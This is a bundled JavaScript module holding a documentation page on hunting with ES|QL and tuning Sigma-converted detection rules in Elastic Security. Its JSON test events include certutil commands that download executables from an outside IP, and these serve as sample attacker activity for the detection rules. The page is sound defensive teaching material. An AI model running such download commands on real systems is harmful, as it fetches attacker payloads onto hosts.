var e=`---
icon: tune
title: Hunting and tuning
description: Hunting with ES|QL and tuning converted rules in Elastic Security.
badges: ["esql", "exceptions", "look-back", "case"]
---

> [!TIP] Do this
> 1. Convert with pySigma Elasticsearch backend 2.3.0 or later, and use \`.caseless\` fields for Lucene and KQL rules on Elastic Defend data.
> 2. Deploy with \`-O loopback_time=4\` and set \`timestamp_override\` to \`event.ingested\`, as Elastic's prebuilt rules do.
> 3. Let analysts add exceptions during triage, then move the lasting ones into Sigma filters each week.
> 4. Suppress noisy but correct rules on \`host.name\` and \`user.name\`, and mark \`low\` rules as building blocks.

This page starts after the [Elastic guide](/docs/elastic), once you've chosen your streams and language.

## Hunting with ES|QL

Explore in Discover's ES|QL mode, then move to Timeline once you have a lead, as its [Correlation tab](https://github.com/elastic/docs-content/blob/main/solutions/security/investigate/timeline.md) runs EQL sequences next to the investigation's alerts and notes. Hunt by stacking: group a behaviour by the field that should be boring and read the rarest values. This hand-written query finds unusual parents of \`certutil.exe\` over two weeks. Parents on one or two hosts are leads, and the common ones are candidate exclusions.

\`\`\`text [ES|QL: rare certutil parents (hand-written)]
from logs-endpoint.events.process-*, logs-windows.sysmon_operational-*
| where @timestamp > now() - 14 days
  and event.action in ("start", "Process creation")
  and to_lower(process.name) == "certutil.exe"
| stats runs = count(*), hosts = count_distinct(host.id) by process.parent.executable
| where hosts <= 2
| sort runs asc
\`\`\`

> [!FIELD] Elastic hunting queries, 2026
> Elastic publishes its hunts in the [hunting folder of detection-rules](https://github.com/elastic/detection-rules/tree/main/hunting), and most of them use this same stack-and-filter shape. Their [Office child process hunt](https://github.com/elastic/detection-rules/blob/main/hunting/windows/queries/microsoft_office_child_processes_with_low_occurrence_frequency.toml) wraps fields in \`to_lower()\` before comparing them, which is the habit the next section explains.

When a hunt turns up a pattern worth alerting on, write it as a Sigma rule instead of saving the ES|QL, so it gets test events, a filter file and a conversion for every backend.

## Case sensitivity

Sigma ignores case by default. Elasticsearch follows the field's mapping, so a rule can match in one language and miss in another. A \`keyword\` field compares exact bytes. A \`text\` field is analysed into lowercase tokens, which suits full-text search but not exact patterns. A \`wildcard\` field, which Elastic Defend uses for \`process.command_line\`, is case-sensitive unless a query asks otherwise.

ES|QL adds its own rule. The documentation for [\`LIKE\` and \`RLIKE\`](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/esql/functions-operators/operators.md) says that both treat even a \`text\` field as \`keyword\`, so pattern matching is case-sensitive. The rule below converts to four Elastic outputs, and the uppercase event in its tests is the one each output has to catch.

\`\`\`sigma live targets="esql@ecs_windows,eql@ecs_windows,lucene@ecs_windows,esql@ecs_windows+ecs_windows_elastic_defend" focus="7-9"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with certutil typed in lowercase", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"},
  {"_expect": true, "_note": "An attacker downloads a payload with certutil typed in uppercase", "Image": "C:\\\\WINDOWS\\\\SYSTEM32\\\\CERTUTIL.EXE", "CommandLine": "CERTUTIL -URLCACHE -F http://203.0.113.5/a.exe a.exe"}
]
\`\`\`

Both events pass here, as the test engine follows Sigma. The converted queries differ. The ES|QL output wraps each field in \`to_lower()\` and lowers the value, so it matches the uppercase event. The EQL output keeps the promise with its \`:\` operator and \`like~\`. The Lucene output compares \`keyword\` fields byte for byte, so in Elasticsearch it would miss the uppercase event.

The fourth target adds the \`ecs_windows_elastic_defend\` [pipeline](/docs/pipelines), which moves \`process.executable\` and the parent fields to their \`.caseless\` subfields. In Elastic Defend data these are \`keyword\` fields with a \`lowercase\` normalizer. Elasticsearch [applies the normalizer](https://github.com/elastic/elasticsearch/blob/main/docs/reference/elasticsearch/mapping-reference/normalizer.md) to the search term in query parsers and term-level queries, so Lucene and KQL searches on \`.caseless\` ignore case. Use it for Lucene and KQL rules. The documentation makes no such promise for ES|QL, which is why the backend lowers both sides there instead.

> [!WARNING] \`.caseless\` stops at 1,024 characters
> In the [Elastic Defend mapping](https://github.com/elastic/endpoint-package/blob/main/package/endpoint/data_stream/process/fields/fields.yml), \`process.command_line.caseless\` has \`ignore_above: 1024\`. A longer command line is stored in the main field but not in \`.caseless\`, so a query on \`.caseless\` does not see it. Encoded PowerShell often runs past that length, so test long command lines against the main field before you rely on the subfield.

> [!FIELD] SigmaHQ, 2026
> [pySigma-backend-elasticsearch 2.3.0](https://pypi.org/project/pysigma-backend-elasticsearch/2.3.0/), released on 17 December 2026, made ES|QL output case-insensitive. Rules converted with 2.2.1 or earlier still compare raw fields, so reconvert and redeploy them. Regular expressions (\`re\`) stay case-sensitive, as Sigma specifies, unless the rule adds \`|i\`.

## Interval and look-back

A rule that **Runs every** 5 minutes with 1 minute of **Additional look-back time** searches the last 6 minutes on each run. Elastic's [rule settings page](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/common-rule-settings.md) recommends at least 1 minute and says the overlap doesn't produce duplicate alerts. Look-back covers a rule that starts late. It can't reach events from an agent that was offline for 20 minutes, as they arrive with an old \`@timestamp\`. For those [late events](/docs/late-events), set a **timestamp override** on \`event.ingested\`.

| Situation | What goes wrong | Fix |
|---|---|---|
| Rule runs 3 minutes late | Events in the gap are skipped | Look-back at least as long as typical delays |
| Agent offline for 20 minutes | Events arrive with old timestamps | Timestamp override on \`event.ingested\` |
| Kibana down for an hour | Every rule has a gap | [Fill rule gaps](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/fill-rule-gaps.md) manually or automatically |
| Aggregating ES\\|QL with long look-back | Overlap is counted twice | Keep look-back short, or suppress by the \`BY\` fields |

> [!FIELD] Elastic prebuilt rules, 2026
> In [elastic/detection-rules](https://github.com/elastic/detection-rules/tree/main/rules/windows), 486 of the 505 Windows rules search \`now-9m\` on the default 5 minute interval, which is 4 minutes of extra look-back. Most of them also set \`timestamp_override = "event.ingested"\`. Copy both settings for your own rules unless you have a reason not to.

The converter's \`siem_rule\` and \`siem_rule_ndjson\` formats default to a 5 minute interval, 1 minute of look-back and no timestamp override. Set the schedule with backend options, and add the override in the deployment step that sets your index patterns.

\`\`\`bash
sigma convert -t esql -p ecs_windows -f siem_rule_ndjson \\
  -O schedule_interval=5 -O loopback_time=4 rules/ > rules.ndjson
\`\`\`

Elastic's [ES|QL rule guide](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/esql.md) warns that \`STATS ... BY\` queries can alert twice on events in the look-back overlap. Deduplication by \`_id\` works only for non-aggregating queries that keep \`METADATA _id, _index, _version\`.

## Max alerts per run

Each rule has a **Max alerts per run** setting, called \`max_signals\` in the API, which defaults to 100. The Kibana setting \`xpack.alerting.rules.run.alerts.max\` caps it for every rule, and the lower of the two wins. For ES|QL rules, the query's \`LIMIT\` also applies, and the rule uses the lowest of the three.

A rule that matches thousands of hosts during a worm outbreak stops at 100 alerts in that run. Raise the limit for the few high-fidelity rules that should fire fleet-wide, such as ransomware precursors, and fix noisy rules with suppression or a filter instead.

## Exceptions or Sigma filters

Elastic [exceptions](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/add-manage-exceptions.md) live in Kibana, attached to a rule or a shared list. Sigma [filters](/docs/pipelines/filters) live in Git and are merged into the query at conversion.

| | Elastic exception | Sigma filter |
|---|---|---|
| Stored in | Kibana | Git, next to the rules |
| Case | Case-sensitive | Ignores case, like any Sigma value |
| Wildcards | \`matches\` operator, on \`keyword\`, \`text\` or \`wildcard\` fields | \`endswith\`, \`contains\` and other modifiers |
| Large lists | Value lists, without wildcards | Inline lists in the filter |
| Visible in the query | No | Yes, as a \`NOT (...)\` clause |

In EQL rules, an exception is checked against every event in a sequence, so excluding one step disables the whole sequence for that value. In ES|QL rules, exceptions can't refer to fields created with \`EVAL\`. Treat exceptions as an inbox: analysts add them during triage, and a weekly review moves the lasting ones into Sigma filters.

> [!TIP] Exclude by signer with a nested condition
> On Elastic Defend data, a signer exception outlives every path change of an updater. \`process.Ext.code_signature\` holds an array of signatures, though, and Elastic's [exceptions guide](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/add-manage-exceptions.md) lists it among the fields that need **Add nested condition**. Written as two flat conditions, \`subject_name\` and \`trusted: true\` can each match a different entry, so a file carrying your vendor's name on an untrusted signature next to some other trusted one slips through. Nest both conditions under \`process.Ext.code_signature\`, and do the same for the \`process.parent\`, \`dll\` and \`file\` variants.

### A filter that is too broad

This certutil rule has a filter for a deployment agent that downloads files with certutil, and the filter checks only the end of the parent path. Before reading on, try to tighten the filter so the third event alerts.

\`\`\`sigma live tutorial targets="esql@ecs_windows,lucene@ecs_windows,eql@ecs_windows" focus="2"
title: Certutil download
id: 2f8e6c1a-9b3d-4e7f-a5c2-1d0b9e8f7a6c
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in jsmith's cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"},
  {"_expect": false, "_note": "The deploy agent runs certutil as SYSTEM to fetch an internal package", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Deploy\\\\deploy-agent.exe", "User": "NT AUTHORITY\\\\SYSTEM", "CommandLine": "certutil -urlcache -f http://deploy.contoso.com/pkg.msi pkg.msi"},
  {"_expect": true, "_note": "An attacker runs certutil from a fake deploy-agent.exe in the Public folder", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Users\\\\Public\\\\deploy-agent.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "certutil -urlcache -f http://203.0.113.5/b.exe b.exe"}
]
\`\`\`
\`\`\`yaml filter focus="8"
title: Deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 2f8e6c1a-9b3d-4e7f-a5c2-1d0b9e8f7a6c # Certutil download
  selection:
    ParentImage|endswith: '\\deploy-agent.exe'
  condition: not selection
\`\`\`

Anyone who can write a file can name it \`deploy-agent.exe\`, and \`endswith\` can't tell \`C:\\Users\\Public\` from \`C:\\Program Files\`. In Elastic the same mistake shows up as an exception on \`process.parent.name\`. Match the full path, which needs administrator rights to write to, and the account the agent runs as.

\`\`\`sigma live targets="esql@ecs_windows,lucene@ecs_windows,eql@ecs_windows" focus="2"
title: Certutil download
id: 2f8e6c1a-9b3d-4e7f-a5c2-1d0b9e8f7a6c
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in jsmith's cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"},
  {"_expect": false, "_note": "The deploy agent runs certutil as SYSTEM to fetch an internal package", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Deploy\\\\deploy-agent.exe", "User": "NT AUTHORITY\\\\SYSTEM", "CommandLine": "certutil -urlcache -f http://deploy.contoso.com/pkg.msi pkg.msi"},
  {"_expect": true, "_note": "An attacker runs certutil from a fake deploy-agent.exe in the Public folder", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Users\\\\Public\\\\deploy-agent.exe", "User": "CONTOSO\\\\jsmith", "CommandLine": "certutil -urlcache -f http://203.0.113.5/b.exe b.exe"}
]
\`\`\`
\`\`\`yaml filter focus="8-10"
title: Deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 2f8e6c1a-9b3d-4e7f-a5c2-1d0b9e8f7a6c # Certutil download
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Deploy\\deploy-agent.exe'
    User: 'NT AUTHORITY\\SYSTEM'
  condition: not selection
\`\`\`

All three events now behave as expected. In the Lucene version the parent path is compared with case, so a deployment tool that reports \`C:\\PROGRAM FILES\\...\` would slip out of the exclusion and alert. In Elastic Defend data, the \`ecs_windows_elastic_defend\` pipeline moves that comparison to \`process.parent.executable.caseless\`.

## Alert suppression

A script that runs every minute on one host produces 1,440 identical alerts a day. [Alert suppression](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/alert-suppression.md) groups matches by up to five fields (three before 9.2) and creates one alert per group. You choose whether a group creates a new alert on each run or once per time window, such as an hour.

Prefer suppression when the activity should stay visible, as it keeps one alert with a count. \`host.name\` and \`user.name\` make a sensible default for process rules. Elastic's guide notes that suppression needs a paid subscription, and that non-aggregating ES|QL rules should sort by \`@timestamp\` ascending so suppression still works when a run hits **Max alerts per run**.

## Building block rules

A [building block rule](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/about-building-block-rules.md) creates alerts that the Alerts table hides by default. These alerts still count towards entity risk scores, and another rule can search them in \`.alerts-security.alerts-*\`. This is how Elastic handles weak signals: several low-confidence rules feed a rule that fires when enough of them happen on one host.

Sigma rules at \`low\` or \`informational\` level make natural building blocks. The converter doesn't set the flag, so this hand-written command adds it to every \`low\` rule in the NDJSON before import.

\`\`\`bash
jq -c 'if .severity == "low" then . + {building_block_type: "default"} else . end' \\
  rules.ndjson > rules.bb.ndjson
\`\`\`

Elastic's own [building block rules](https://github.com/elastic/detection-rules/tree/main/rules_building_block) use the same field, \`building_block_type = "default"\`, in their TOML source. It's best to keep the downstream rule in Sigma as well, as a [correlation](/docs/deeper/spraying) over the base rules, so that the logic that combines the signals is reviewed alongside the signals themselves.

## References

- [Elastic: Common rule settings](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/common-rule-settings.md)
- [Elastic: Fill rule execution gaps](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/fill-rule-gaps.md)
- [Elastic: ES|QL rules](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/esql.md)
- [Elastic: Add and manage exceptions](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/add-manage-exceptions.md)
- [Elastic: Alert suppression](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/alert-suppression.md)
- [Elastic: About building block rules](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/about-building-block-rules.md)
- [Elastic: Timeline](https://github.com/elastic/docs-content/blob/main/solutions/security/investigate/timeline.md)
- [Elasticsearch: ES|QL operators](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/esql/functions-operators/operators.md)
- [Elasticsearch: normalizer](https://github.com/elastic/elasticsearch/blob/main/docs/reference/elasticsearch/mapping-reference/normalizer.md)
- [Elastic Defend process field mappings](https://github.com/elastic/endpoint-package/blob/main/package/endpoint/data_stream/process/fields/fields.yml)
- [elastic/detection-rules: hunting](https://github.com/elastic/detection-rules/tree/main/hunting)
- [pySigma Elasticsearch backend](https://github.com/SigmaHQ/pySigma-backend-elasticsearch)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [Elastic: Create and manage value lists](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/create-manage-value-lists.md)
- [Elastic Security Labs: Triaging noisy curl and wget alerts with ES|QL COMPLETION](https://www.elastic.co/security-labs/esql-completion-curl-wget-detection-triage)
`;export{e as default};
//# sourceMappingURL=tuning-CAafh0rk.js.map